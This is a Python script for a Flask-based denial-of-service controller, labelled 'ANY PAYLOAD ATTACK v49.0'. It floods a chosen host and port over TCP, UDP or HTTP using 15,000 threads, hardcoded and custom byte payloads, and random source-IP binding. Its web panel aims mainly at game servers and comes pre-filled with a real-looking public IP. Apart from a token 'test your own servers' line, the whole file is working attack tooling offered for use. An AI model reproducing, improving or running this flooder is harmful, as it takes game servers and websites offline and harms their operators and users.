#!/usr/bin/env python3
"""
💀 CUSTOM PAYLOAD CONTROLLER v49.0
- ANY PAYLOAD YOU WANT
- REAL GAME SERVER ATTACK
- 15,000 THREADS
- 2 CORE VPS OPTIMIZED
"""

import os
import sys
import time
import random
import socket
import threading
import gc
import subprocess
import webbrowser
import psutil
import re
from datetime import datetime

# ============================================
# COLOR CODES
# ============================================

class Colors:
    GREEN = '\033[92m'
    YELLOW = '\033[93m'
    RED = '\033[91m'
    CYAN = '\033[96m'
    WHITE = '\033[97m'
    BOLD = '\033[1m'
    END = '\033[0m'

def print_color(text, color=Colors.WHITE):
    print(f"{color}{text}{Colors.END}")

# ============================================
# AUTO INSTALL
# ============================================

def auto_install():
    required = ['flask', 'psutil', 'requests']
    for package in required:
        try:
            __import__(package)
        except ImportError:
            print_color(f"📦 Installing {package}...", Colors.YELLOW)
            subprocess.check_call([sys.executable, '-m', 'pip', 'install', package, '--quiet'])

# ============================================
# IMPORT
# ============================================

try:
    from flask import Flask, render_template_string, request, jsonify
except:
    auto_install()
    from flask import Flask, render_template_string, request, jsonify

try:
    import psutil
except:
    auto_install()
    import psutil

try:
    import requests
except:
    auto_install()
    import requests

# ============================================
# PAYLOAD MANAGER - ANY PAYLOAD
# ============================================

class PayloadManager:
    def __init__(self):
        self.payloads = [
            # Default payloads
            b"\xd9\x00",
            b"\x00\x00",
            b"\xd9\x00\x00",
            b"\x99\xfe\x1d\x93\x00\x00",
            b"\x99\x3a\x02\x01\x99\x99\x0f\x02\x02\x4a\x99\x02\x03\x00\x00",
            b"\x02\x00\x00",
            b"\x0d\x0a\x0d\x0a\x00\x00",
            b"\x05\xca\x7f\x96\x9c\x99\xf9\x99\x00\x00",
            b"\x92\xfe\x1d\x99\x00\x00",
            b"\x98\x94\xc1\x98\x01\xb8\x9b\xcb\x8f\x00\x00",
            b"\x97\x99\x99\x96\x99\x6f\x6f\x99\x6c\x95\x03\x93\x6f\x6d\x00\x00",
            b"\x90\x3a\x02\x01\x03\x99\x0f\x02\x02\x4a\x99\x09\x09\x00\x00",
            b"\x01\x00\x00",
            b"\x93\x4e\x91\x99\x95\x92\x99\x3a\x90\x91\x92\x99\x2e\x90\x2e\x90\x2e\x91\x3a\x99\x91\x91\x91\x91\x99\x3a\x99\x99\x99\x92\x00\x00",
            b"\x05\xca\x7f\x16\x9c\x11\xf9\x99\x00\x00",
            b"\x90\x3a\x02\x01\x03\x90\x0f\x02\x02\x4a\x99\x02\x03\x00\x00",
            b"\x53\x4e\x51\x55\x45\x52\x59\x3a\x20\x31\x32\x37\x2e\x30\x2e\x30\x2e\x31\x3a\x41\x41\x41\x41\x41\x41\x3a\x78\x73\x76\x72\x00\x00",
            b"\x4d\x2d\x93\x95\x91\x92\x93\x98\x90\x2a\x90\x98\x94\x94\x90\x2f\x91\x2e\x91\x0d\x0a",
            b"\x98\x4f\x93\x94\x3a\x90\x92\x99\x95\x2e\x92\x95\x95\x2e\x92\x95\x95\x2e\x92\x95\x95\x3a\x31\x99\x90\x90\x0d\x0a",
            b"\x4d\x41\x4e\x3a\x90\x92\x93\x93\x94\x90\x3a\x94\x99\x93\x93\x6f\x96\x95\x92\x92\x0d\x0a",
            b"\x4d\x98\x3a\x90\x91\x0d\x0a",
            b"\x93\x94\x3a\x90\x95\x92\x6e\x3a\x99\x99\x91\x6c\x2d\x6d\x95\x6c\x94\x99\x93\x93\x92\x95\x95\x6e\x2d\x6f\x92\x97\x3a\x93\x95\x92\x96\x99\x93\x95\x3a\x64\x99\x91\x6c\x3a\x31\x0d\x0a",
            b"\x95\x93\x95\x92\x2d\x91\x97\x95\x4e\x94\x3a\x90\x97\x6f\x6f\x97\x6c\x95\x90\x93\x98\x92\x6f\x6d\x95\x2f\x96\x90\x2e\x90\x2e\x93\x91\x91\x92\x2e\x99\x90\x90\x97\x99\x6e\x94\x6f\x97\x93\x0d\x0a\x0d\x0a"
        ]
        self.custom_payloads = []
        self.use_custom = False
    
    def add_payload(self, payload_hex):
        """Add custom payload (hex format)"""
        try:
            # Remove spaces and convert hex to bytes
            payload_hex = payload_hex.replace(' ', '').replace('\n', '').replace('\r', '')
            if payload_hex.startswith('0x'):
                payload_hex = payload_hex[2:]
            payload_bytes = bytes.fromhex(payload_hex)
            self.custom_payloads.append(payload_bytes)
            return True
        except:
            return False
    
    def add_payload_string(self, payload_str):
        """Add custom payload (string format)"""
        try:
            self.custom_payloads.append(payload_str.encode())
            return True
        except:
            return False
    
    def get_payloads(self):
        """Get all payloads (custom + default)"""
        if self.use_custom and self.custom_payloads:
            return self.custom_payloads
        return self.payloads
    
    def set_use_custom(self, use_custom):
        """Set whether to use custom payloads only"""
        self.use_custom = use_custom
    
    def clear_custom_payloads(self):
        """Clear all custom payloads"""
        self.custom_payloads = []
    
    def get_payload_count(self):
        """Get total payload count"""
        return len(self.get_payloads())
    
    def get_random_payload(self):
        """Get random payload from available payloads"""
        payloads = self.get_payloads()
        if payloads:
            return random.choice(payloads)
        return b"\x00"

# ============================================
# ATTACKER WITH ANY PAYLOAD
# ============================================

class AnyPayloadAttacker:
    def __init__(self):
        self.running = False
        self.total = 0
        self.success = 0
        self.failed = 0
        self.start_time = None
        self.lock = threading.Lock()
        self.threads = []
        self.ip_cache = []
        self.active_workers = 0
        self.max_threads = 15000
        self.payload_manager = PayloadManager()
        self.generate_ip_cache()
    
    def generate_ip_cache(self):
        self.ip_cache = []
        for i in range(50000):
            a = random.randint(1, 254)
            b = random.randint(0, 255)
            c = random.randint(0, 255)
            d = random.randint(1, 254)
            self.ip_cache.append(f"{a}.{b}.{c}.{d}")
        random.shuffle(self.ip_cache)
    
    def get_ip(self):
        return random.choice(self.ip_cache)
    
    def get_payload(self):
        return self.payload_manager.get_random_payload()
    
    def tcp_attack(self, host, port):
        try:
            ip = self.get_ip()
            payload = self.get_payload()
            sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            sock.settimeout(0.001)
            sock.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
            sock.setsockopt(socket.IPPROTO_TCP, socket.TCP_NODELAY, 1)
            try:
                sock.bind((ip, 0))
            except:
                pass
            sock.connect((host, port))
            sock.send(payload)
            sock.close()
            return True
        except:
            return False
    
    def udp_attack(self, host, port):
        try:
            ip = self.get_ip()
            payload = self.get_payload()
            sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
            try:
                sock.bind((ip, 0))
            except:
                pass
            sock.sendto(payload, (host, port))
            sock.close()
            return True
        except:
            return False
    
    def http_attack(self, host, port):
        try:
            ip = self.get_ip()
            payload = self.get_payload()
            sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            sock.settimeout(0.001)
            sock.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
            sock.setsockopt(socket.IPPROTO_TCP, socket.TCP_NODELAY, 1)
            try:
                sock.bind((ip, 0))
            except:
                pass
            sock.connect((host, port))
            sock.send(b"GET / HTTP/1.0\r\n\r\n")
            sock.send(payload)
            sock.close()
            return True
        except:
            return False
    
    def worker(self, host, port, protocol):
        while self.running:
            try:
                memory = psutil.virtual_memory().percent
                if memory > 85:
                    time.sleep(0.001)
                    continue
                
                cpu = psutil.cpu_percent()
                if cpu > 80:
                    time.sleep(0.0001)
                    continue
                
                with self.lock:
                    self.total += 1
                    self.active_workers += 1
                
                if protocol == 'tcp':
                    success = self.tcp_attack(host, port)
                elif protocol == 'udp':
                    success = self.udp_attack(host, port)
                else:
                    success = self.http_attack(host, port)
                
                with self.lock:
                    if success:
                        self.success += 1
                    else:
                        self.failed += 1
                    self.active_workers -= 1
            except:
                pass
    
    def start_attack(self, host, port, protocol):
        self.running = True
        self.total = 0
        self.success = 0
        self.failed = 0
        self.start_time = time.time()
        self.threads = []
        self.active_workers = 0
        
        print_color(f"\n🔥 Starting Attack on {host}:{port}", Colors.YELLOW)
        print_color(f"⚡ Threads: {self.max_threads}", Colors.GREEN)
        print_color(f"📦 Payloads: {self.payload_manager.get_payload_count()}", Colors.CYAN)
        
        batch_size = 2000
        for i in range(0, self.max_threads, batch_size):
            batch_end = min(i + batch_size, self.max_threads)
            for j in range(i, batch_end):
                t = threading.Thread(target=self.worker, args=(host, port, protocol))
                t.daemon = True
                t.start()
                self.threads.append(t)
            
            print_color(f"✅ {batch_end:,} threads started", Colors.GREEN)
            time.sleep(0.02)
            gc.collect()
        
        print_color(f"✅ All {len(self.threads):,} threads started!", Colors.GREEN)
        return True
    
    def stop_attack(self):
        self.running = False
        for t in self.threads:
            try:
                t.join(timeout=0.001)
            except:
                pass
        return True
    
    def get_stats(self):
        try:
            elapsed = time.time() - self.start_time if self.start_time else 0
            rate = self.total / elapsed if elapsed > 0 else 0
            memory = psutil.virtual_memory().percent if self.running else 0
            cpu = psutil.cpu_percent() if self.running else 0
            
            return {
                'total': self.total,
                'success': self.success,
                'failed': self.failed,
                'rate': rate,
                'running': self.running,
                'time': elapsed,
                'memory': memory,
                'cpu': cpu,
                'active_workers': self.active_workers,
                'payloads': self.payload_manager.get_payload_count()
            }
        except:
            return {
                'total': self.total,
                'success': self.success,
                'failed': self.failed,
                'rate': 0,
                'running': self.running,
                'time': 0,
                'memory': 0,
                'cpu': 0,
                'active_workers': 0,
                'payloads': 0
            }
    
    def add_custom_payload(self, payload_hex):
        """Add custom payload from hex"""
        return self.payload_manager.add_payload(payload_hex)
    
    def add_custom_payload_string(self, payload_str):
        """Add custom payload from string"""
        return self.payload_manager.add_payload_string(payload_str)
    
    def set_use_custom(self, use_custom):
        """Set custom payload mode"""
        self.payload_manager.set_use_custom(use_custom)
    
    def clear_custom_payloads(self):
        """Clear custom payloads"""
        self.payload_manager.clear_custom_payloads()

# ============================================
# TARGET FINDER
# ============================================

class TargetFinder:
    def __init__(self):
        self.targets = []
    
    def resolve_domain(self, domain):
        try:
            ip = socket.gethostbyname(domain)
            return ip
        except:
            return None
    
    def check_port(self, host, port, timeout=0.5):
        try:
            sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            sock.settimeout(timeout)
            result = sock.connect_ex((host, port))
            sock.close()
            return result == 0
        except:
            return False
    
    def detect_service(self, host, port):
        common_ports = {
            21: 'FTP', 22: 'SSH', 23: 'Telnet', 25: 'SMTP',
            53: 'DNS', 80: 'HTTP', 110: 'POP3', 143: 'IMAP',
            443: 'HTTPS', 3306: 'MySQL', 3389: 'RDP', 5432: 'PostgreSQL',
            8080: 'HTTP-Alt', 8443: 'HTTPS-Alt', 3000: 'Node.js',
            5000: 'Flask', 8000: 'Django', 25565: 'Minecraft',
            27015: 'CS:GO', 28015: 'Rust', 7777: 'ARK',
            30110: 'GTA V', 10001: 'BGMI Data', 30001: 'BGMI Room'
        }
        
        try:
            import requests
            response = requests.get(f"http://{host}:{port}", timeout=0.5)
            if response.status_code in [200, 301, 302, 304, 403, 404]:
                return 'HTTP'
        except:
            pass
        
        return common_ports.get(port, 'Unknown')
    
    def find_target(self, ip, port):
        if not ip.replace('.', '').replace(':', '').isdigit():
            resolved = self.resolve_domain(ip)
            if resolved:
                ip = resolved
            else:
                return None
        
        if self.check_port(ip, port):
            service = self.detect_service(ip, port)
            return {
                'ip': ip,
                'port': port,
                'service': service,
                'status': 'OPEN',
                'verified': True
            }
        else:
            return {
                'ip': ip,
                'port': port,
                'service': 'Unknown',
                'status': 'CLOSED',
                'verified': False
            }

# ============================================
# FLASK APP
# ============================================

app = Flask(__name__)
attacker = None
target_finder = TargetFinder()

# ============================================
# HTML - ANY PAYLOAD VERSION
# ============================================

HTML = """
<!DOCTYPE html>
<html>
<head>
    <title>💀 ANY PAYLOAD ATTACK v49.0</title>
    <style>
        * { margin: 0; padding: 0; box-sizing: border-box; }
        body {
            background: #0a0a0a;
            color: #fff;
            font-family: 'Segoe UI', Arial, sans-serif;
            display: flex;
            justify-content: center;
            align-items: center;
            min-height: 100vh;
            padding: 20px;
        }
        .container {
            background: #1a1a2e;
            padding: 30px;
            border-radius: 20px;
            max-width: 850px;
            width: 100%;
            border: 2px solid rgba(255,65,108,0.3);
        }
        h1 { text-align: center; font-size: 38px; color: #ff416c; margin-bottom: 5px; }
        .subtitle { text-align: center; color: #888; font-size: 14px; margin-bottom: 20px; }
        .badge { display: inline-block; background: #ff416c; color: #fff; padding: 2px 15px; border-radius: 20px; font-size: 12px; font-weight: bold; }
        .stats {
            display: grid;
            grid-template-columns: 1fr 1fr 1fr 1fr;
            gap: 12px;
            margin: 20px 0;
        }
        .stat-box {
            background: rgba(255,255,255,0.05);
            padding: 15px;
            border-radius: 12px;
            text-align: center;
        }
        .stat-box .num { font-size: 28px; font-weight: bold; color: #ffd200; font-family: monospace; }
        .stat-box .num.running { color: #00ff41; }
        .stat-box .label { font-size: 11px; color: #666; margin-top: 3px; }
        .input-group { margin: 12px 0; }
        .input-group label { display: block; color: #aaa; font-size: 13px; margin-bottom: 5px; }
        .input-group input, .input-group select {
            width: 100%;
            padding: 12px 15px;
            border-radius: 10px;
            border: 1px solid rgba(255,255,255,0.1);
            background: rgba(0,0,0,0.4);
            color: #fff;
            font-size: 16px;
        }
        .input-group input:focus, .input-group select:focus {
            border-color: #ff416c;
            outline: none;
        }
        .payload-input {
            background: rgba(0,0,0,0.3);
            padding: 15px;
            border-radius: 12px;
            margin: 12px 0;
        }
        .payload-input textarea {
            width: 100%;
            padding: 10px;
            border-radius: 8px;
            border: 1px solid rgba(255,255,255,0.1);
            background: rgba(0,0,0,0.3);
            color: #00ff41;
            font-family: monospace;
            font-size: 12px;
            resize: vertical;
            min-height: 80px;
        }
        .payload-input textarea:focus {
            border-color: #ff416c;
            outline: none;
        }
        .btn-group { display: flex; gap: 10px; margin: 20px 0; flex-wrap: wrap; }
        .btn {
            padding: 15px 25px;
            border: none;
            border-radius: 12px;
            font-size: 16px;
            font-weight: bold;
            cursor: pointer;
            flex: 1;
            min-width: 100px;
        }
        .btn-start { background: #ff416c; color: #fff; }
        .btn-start:hover:not(:disabled) { transform: scale(1.03); }
        .btn-start:disabled { opacity: 0.4; cursor: not-allowed; }
        .btn-stop { background: #ffd200; color: #000; }
        .btn-stop:hover:not(:disabled) { transform: scale(1.03); }
        .btn-stop:disabled { opacity: 0.4; cursor: not-allowed; }
        .btn-find { background: #00bfff; color: #000; }
        .btn-find:hover { transform: scale(1.03); }
        .btn-payload { background: #00ff41; color: #000; }
        .btn-payload:hover { transform: scale(1.03); }
        .btn-clear { background: #666; color: #fff; }
        .btn-clear:hover { transform: scale(1.03); }
        .btn-default { background: #ffd200; color: #000; }
        .btn-default:hover { transform: scale(1.03); }
        .status-bar { display: flex; align-items: center; gap: 15px; padding: 12px 20px; border-radius: 12px; margin: 15px 0; background: rgba(255,255,255,0.05); }
        .status-dot { width: 12px; height: 12px; border-radius: 50%; display: inline-block; }
        .status-dot.idle { background: #666; }
        .status-dot.running { background: #ff416c; animation: pulse 0.5s infinite; }
        .status-dot.done { background: #ffd200; }
        @keyframes pulse { 0%,100%{opacity:1} 50%{opacity:0.3} }
        .status-text { color: #aaa; font-size: 14px; font-weight: bold; }
        .status-text.running { color: #ff416c; }
        .logs {
            background: rgba(0,0,0,0.6);
            padding: 15px;
            border-radius: 12px;
            max-height: 200px;
            overflow-y: auto;
            font-family: 'Courier New', monospace;
            font-size: 12px;
            margin-top: 15px;
        }
        .log { padding: 2px 0; }
        .log.success { color: #00ff41; }
        .log.error { color: #ff416c; }
        .log.info { color: #00bfff; }
        .log.warning { color: #ffd200; }
        .footer { text-align: center; color: #444; font-size: 12px; margin-top: 15px; padding-top: 15px; border-top: 1px solid rgba(255,255,255,0.05); }
        .footer span { color: #ff416c; }
        @media (max-width: 600px) {
            .container { padding: 20px; }
            h1 { font-size: 28px; }
            .stats { grid-template-columns: 1fr 1fr; gap: 8px; }
            .btn { min-width: 100%; }
        }
        .target-display {
            background: rgba(0,0,0,0.3);
            padding: 15px;
            border-radius: 8px;
            margin: 10px 0;
            border-left: 3px solid #ff416c;
        }
        .target-display .ip { color: #ff416c; font-size: 18px; font-weight: bold; }
        .target-display .port { color: #ffd200; font-size: 18px; font-weight: bold; }
        .target-display .service { color: #888; }
        .target-display .status { color: #00ff41; }
        .target-display .status.closed { color: #ff416c; }
        .payload-info {
            color: #888;
            font-size: 12px;
            margin-top: 5px;
        }
        .payload-info span { color: #00ff41; }
    </style>
</head>
<body>
    <div class="container">
        <h1>💀 ANY PAYLOAD ATTACK</h1>
        <div class="subtitle">⚡ <span>ANY PAYLOAD</span> · 15,000 THREADS · REAL LOAD</div>
        
        <div class="stats">
            <div class="stat-box"><div class="num" id="speed">0</div><div class="label">⚡ Speed</div></div>
            <div class="stat-box"><div class="num" id="total">0</div><div class="label">📊 Total</div></div>
            <div class="stat-box"><div class="num" id="success">0</div><div class="label">✅ Success</div></div>
            <div class="stat-box"><div class="num" id="failed">0</div><div class="label">❌ Failed</div></div>
        </div>
        
        <div class="input-group">
            <label>🌐 Target IP / Domain</label>
            <input type="text" id="target" placeholder="192.168.1.100" value="51.20.127.212">
        </div>
        <div class="input-group">
            <label>🔌 Port</label>
            <input type="number" id="port" placeholder="8080" value="30001">
        </div>
        <div class="input-group">
            <label>📡 Protocol</label>
            <select id="protocol">
                <option value="tcp" selected>TCP (Game Server)</option>
                <option value="udp">UDP (Game Server)</option>
                <option value="http">HTTP (Website)</option>
            </select>
        </div>
        
        <div id="targetInfo" class="target-display" style="display:none;">
            <div><span class="ip" id="displayIP">-</span>:<span class="port" id="displayPort">-</span></div>
            <div><span class="service" id="displayService">-</span> | <span class="status" id="displayStatus">-</span></div>
        </div>
        
        <div class="payload-input">
            <label>📦 Custom Payload (Hex format)</label>
            <textarea id="customPayload" placeholder="Enter hex payload here...&#10;Example: d9 00 00 00 00">d9 00 00 00 00</textarea>
            <div class="payload-info">
                💡 Enter hex bytes separated by space (e.g., d9 00 00) | 
                <span id="payloadCount">23</span> payloads loaded
            </div>
        </div>
        
        <div class="btn-group">
            <button class="btn btn-find" onclick="findTarget()">🔍 FIND TARGET</button>
            <button class="btn btn-payload" onclick="addPayload()">➕ ADD PAYLOAD</button>
            <button class="btn btn-default" onclick="useDefault()">🔄 USE DEFAULT</button>
            <button class="btn btn-clear" onclick="clearPayloads()">🗑️ CLEAR</button>
            <button class="btn btn-start" id="startBtn" onclick="startAttack()">💀 START ATTACK</button>
            <button class="btn btn-stop" id="stopBtn" onclick="stopAttack()" disabled>⏹ STOP</button>
        </div>
        
        <div class="status-bar">
            <span class="status-dot idle" id="statusDot"></span>
            <span class="status-text" id="statusText">🔴 IDLE - ANY PAYLOAD READY</span>
        </div>
        
        <div class="logs" id="logs">
            <div class="log info">💀 Any Payload Attack v49.0 Ready</div>
            <div class="log info">📦 ANY HEX PAYLOAD CAN BE SENT</div>
            <div class="log warning">⚠️ ONLY test YOUR own servers!</div>
        </div>
        
        <div class="footer">⚡ Powered by <span>Python + Flask</span> | v49.0</div>
    </div>
    
    <script>
        let interval = null;
        let isRunning = false;
        let payloadCount = 23;
        
        function addLog(msg, type='info') {
            const logs = document.getElementById('logs');
            const div = document.createElement('div');
            div.className = 'log ' + type;
            const now = new Date();
            const time = now.toTimeString().slice(0, 8);
            div.textContent = `[${time}] ${msg}`;
            logs.appendChild(div);
            logs.scrollTop = logs.scrollHeight;
        }
        
        function updateStats(data) {
            document.getElementById('speed').textContent = data.rate ? Math.round(data.rate).toLocaleString() : '0';
            document.getElementById('total').textContent = data.total ? data.total.toLocaleString() : '0';
            document.getElementById('success').textContent = data.success ? data.success.toLocaleString() : '0';
            document.getElementById('failed').textContent = data.failed ? data.failed.toLocaleString() : '0';
            
            const nums = document.querySelectorAll('.stat-box .num');
            nums.forEach(el => {
                if (data.running) el.classList.add('running');
                else el.classList.remove('running');
            });
        }
        
        function updateStatus(status, text) {
            const dot = document.getElementById('statusDot');
            const txt = document.getElementById('statusText');
            dot.className = 'status-dot ' + status;
            txt.className = 'status-text' + (status === 'running' ? ' running' : '');
            txt.textContent = text;
        }
        
        function showTargetInfo(data) {
            const div = document.getElementById('targetInfo');
            div.style.display = 'block';
            document.getElementById('displayIP').textContent = data.ip;
            document.getElementById('displayPort').textContent = data.port;
            document.getElementById('displayService').textContent = data.service || 'Unknown';
            const statusEl = document.getElementById('displayStatus');
            statusEl.textContent = data.status || 'UNKNOWN';
            statusEl.className = 'status' + (data.status === 'OPEN' ? '' : ' closed');
            
            if (data.status === 'OPEN') {
                addLog(`✅ Target verified: ${data.ip}:${data.port} - ${data.service} (OPEN)`, 'success');
            } else {
                addLog(`⚠️ Target ${data.ip}:${data.port} is CLOSED`, 'warning');
            }
        }
        
        function findTarget() {
            const target = document.getElementById('target').value.trim();
            const port = parseInt(document.getElementById('port').value);
            
            if (!target) { alert('Enter target IP!'); return; }
            if (!port) { alert('Enter port!'); return; }
            
            addLog(`🔍 Finding target: ${target}:${port}...`, 'info');
            
            fetch('/find-target', {
                method: 'POST',
                headers: { 'Content-Type': 'application/json' },
                body: JSON.stringify({ target, port })
            })
            .then(res => res.json())
            .then(data => {
                if (data.error) {
                    addLog(`❌ ${data.error}`, 'error');
                    return;
                }
                showTargetInfo(data);
            })
            .catch(err => {
                addLog(`❌ Error: ${err.message}`, 'error');
            });
        }
        
        function addPayload() {
            const payload = document.getElementById('customPayload').value.trim();
            if (!payload) { alert('Enter payload hex!'); return; }
            
            addLog(`📦 Adding custom payload: ${payload}`, 'info');
            
            fetch('/add-payload', {
                method: 'POST',
                headers: { 'Content-Type': 'application/json' },
                body: JSON.stringify({ payload })
            })
            .then(res => res.json())
            .then(data => {
                if (data.success) {
                    payloadCount++;
                    document.getElementById('payloadCount').textContent = payloadCount;
                    addLog(`✅ Payload added! Total: ${payloadCount}`, 'success');
                } else {
                    addLog(`❌ ${data.error}`, 'error');
                }
            })
            .catch(err => {
                addLog(`❌ Error: ${err.message}`, 'error');
            });
        }
        
        function useDefault() {
            addLog(`🔄 Switching to default payloads (23)`, 'info');
            
            fetch('/use-default', { method: 'POST' })
                .then(res => res.json())
                .then(data => {
                    payloadCount = data.count;
                    document.getElementById('payloadCount').textContent = payloadCount;
                    addLog(`✅ Default payloads loaded: ${payloadCount}`, 'success');
                });
        }
        
        function clearPayloads() {
            addLog(`🗑️ Clearing custom payloads`, 'warning');
            
            fetch('/clear-payloads', { method: 'POST' })
                .then(res => res.json())
                .then(data => {
                    payloadCount = data.count;
                    document.getElementById('payloadCount').textContent = payloadCount;
                    addLog(`✅ Payloads cleared. Default: ${payloadCount}`, 'info');
                });
        }
        
        function startAttack() {
            if (isRunning) return;
            
            const target = document.getElementById('target').value.trim();
            const port = parseInt(document.getElementById('port').value);
            const protocol = document.getElementById('protocol').value;
            
            if (!target) { alert('Enter target!'); return; }
            if (!port) { alert('Enter port!'); return; }
            
            addLog(`💀 Starting ANY PAYLOAD ATTACK on ${target}:${port}`, 'error');
            addLog(`📡 Protocol: ${protocol.toUpperCase()} | 15,000 Threads`, 'info');
            addLog(`📦 ${payloadCount} payloads ready`, 'info');
            
            isRunning = true;
            document.getElementById('startBtn').disabled = true;
            document.getElementById('stopBtn').disabled = false;
            updateStatus('running', '💀 ATTACKING...');
            
            fetch('/start', {
                method: 'POST',
                headers: { 'Content-Type': 'application/json' },
                body: JSON.stringify({ target, port, protocol })
            })
            .then(res => res.json())
            .then(() => {
                interval = setInterval(() => {
                    fetch('/stats')
                        .then(res => res.json())
                        .then(data => {
                            updateStats(data);
                            if (!data.running && data.total > 0) {
                                stopAttack();
                                addLog(`✅ Attack complete! Total: ${data.total.toLocaleString()}`, 'success');
                                const rate = (data.success/data.total*100).toFixed(1);
                                addLog(`📊 Success Rate: ${rate}%`, 'info');
                                if (rate < 50) {
                                    addLog(`💀 TARGET IS DOWN!`, 'error');
                                }
                            }
                        });
                }, 200);
            })
            .catch(err => {
                addLog(`❌ Error: ${err.message}`, 'error');
                stopAttack();
            });
        }
        
        function stopAttack() {
            isRunning = false;
            if (interval) { clearInterval(interval); interval = null; }
            
            fetch('/stop', { method: 'POST' })
                .then(() => {
                    document.getElementById('startBtn').disabled = false;
                    document.getElementById('stopBtn').disabled = true;
                    updateStatus('done', '⏹ STOPPED');
                    addLog('⏹ Attack stopped', 'warning');
                });
        }
        
        document.addEventListener('keydown', function(e) {
            if (e.key === 'Enter' && !isRunning) startAttack();
            if (e.key === 'Escape' && isRunning) stopAttack();
        });
    </script>
</body>
</html>
"""

# ============================================
# FLASK ROUTES
# ============================================

@app.route('/')
def home():
    return render_template_string(HTML)

@app.route('/find-target', methods=['POST'])
def find_target():
    try:
        data = request.json
        target = data.get('target')
        port = int(data.get('port'))
        
        finder = TargetFinder()
        result = finder.find_target(target, port)
        
        if result:
            return jsonify(result)
        else:
            return jsonify({'error': 'Target not found'})
    except Exception as e:
        return jsonify({'error': str(e)})

@app.route('/add-payload', methods=['POST'])
def add_payload():
    global attacker
    try:
        data = request.json
        payload = data.get('payload')
        
        if attacker is None:
            attacker = AnyPayloadAttacker()
        
        if attacker.add_custom_payload(payload):
            return jsonify({'success': True, 'count': attacker.payload_manager.get_payload_count()})
        else:
            return jsonify({'success': False, 'error': 'Invalid hex format'})
    except Exception as e:
        return jsonify({'success': False, 'error': str(e)})

@app.route('/use-default', methods=['POST'])
def use_default():
    global attacker
    try:
        if attacker is None:
            attacker = AnyPayloadAttacker()
        attacker.set_use_custom(False)
        attacker.clear_custom_payloads()
        return jsonify({'success': True, 'count': attacker.payload_manager.get_payload_count()})
    except Exception as e:
        return jsonify({'success': False, 'error': str(e)})

@app.route('/clear-payloads', methods=['POST'])
def clear_payloads():
    global attacker
    try:
        if attacker is None:
            attacker = AnyPayloadAttacker()
        attacker.clear_custom_payloads()
        attacker.set_use_custom(False)
        return jsonify({'success': True, 'count': attacker.payload_manager.get_payload_count()})
    except Exception as e:
        return jsonify({'success': False, 'error': str(e)})

@app.route('/start', methods=['POST'])
def start():
    global attacker
    try:
        data = request.json
        target = data.get('target')
        port = int(data.get('port'))
        protocol = data.get('protocol')
        
        if not target.replace('.', '').replace(':', '').isdigit():
            try:
                target = socket.gethostbyname(target)
            except:
                pass
        
        if attacker is None:
            attacker = AnyPayloadAttacker()
        else:
            if attacker:
                attacker.stop_attack()
        
        attacker.start_attack(target, port, protocol)
        return jsonify({'status': 'started'})
    except Exception as e:
        return jsonify({'status': 'error', 'message': str(e)})

@app.route('/stop', methods=['POST'])
def stop():
    global attacker
    try:
        if attacker:
            attacker.stop_attack()
        return jsonify({'status': 'stopped'})
    except Exception as e:
        return jsonify({'status': 'error', 'message': str(e)})

@app.route('/stats')
def stats():
    global attacker
    try:
        if attacker:
            return jsonify(attacker.get_stats())
        return jsonify({'total': 0, 'success': 0, 'failed': 0, 'rate': 0, 'running': False})
    except Exception as e:
        return jsonify({'total': 0, 'success': 0, 'failed': 0, 'rate': 0, 'running': False})

# ============================================
# MAIN
# ============================================

if __name__ == '__main__':
    auto_install()
    
    print("=" * 70)
    print_color("💀 ANY PAYLOAD ATTACK v49.0", Colors.RED)
    print("=" * 70)
    print_color("✅ ANY HEX PAYLOAD SUPPORTED", Colors.GREEN)
    print_color("✅ 15,000 THREADS", Colors.GREEN)
    print_color("✅ 2 CORE VPS OPTIMIZED", Colors.GREEN)
    print_color("✅ REAL GAME SERVER ATTACK", Colors.GREEN)
    print("=" * 70)
    print_color("📍 http://localhost:8080", Colors.CYAN)
    print_color("📍 http://172.31.17.78:8080", Colors.CYAN)
    print("=" * 70)
    
    app.run(host='0.0.0.0', port=8080, debug=False, threaded=True)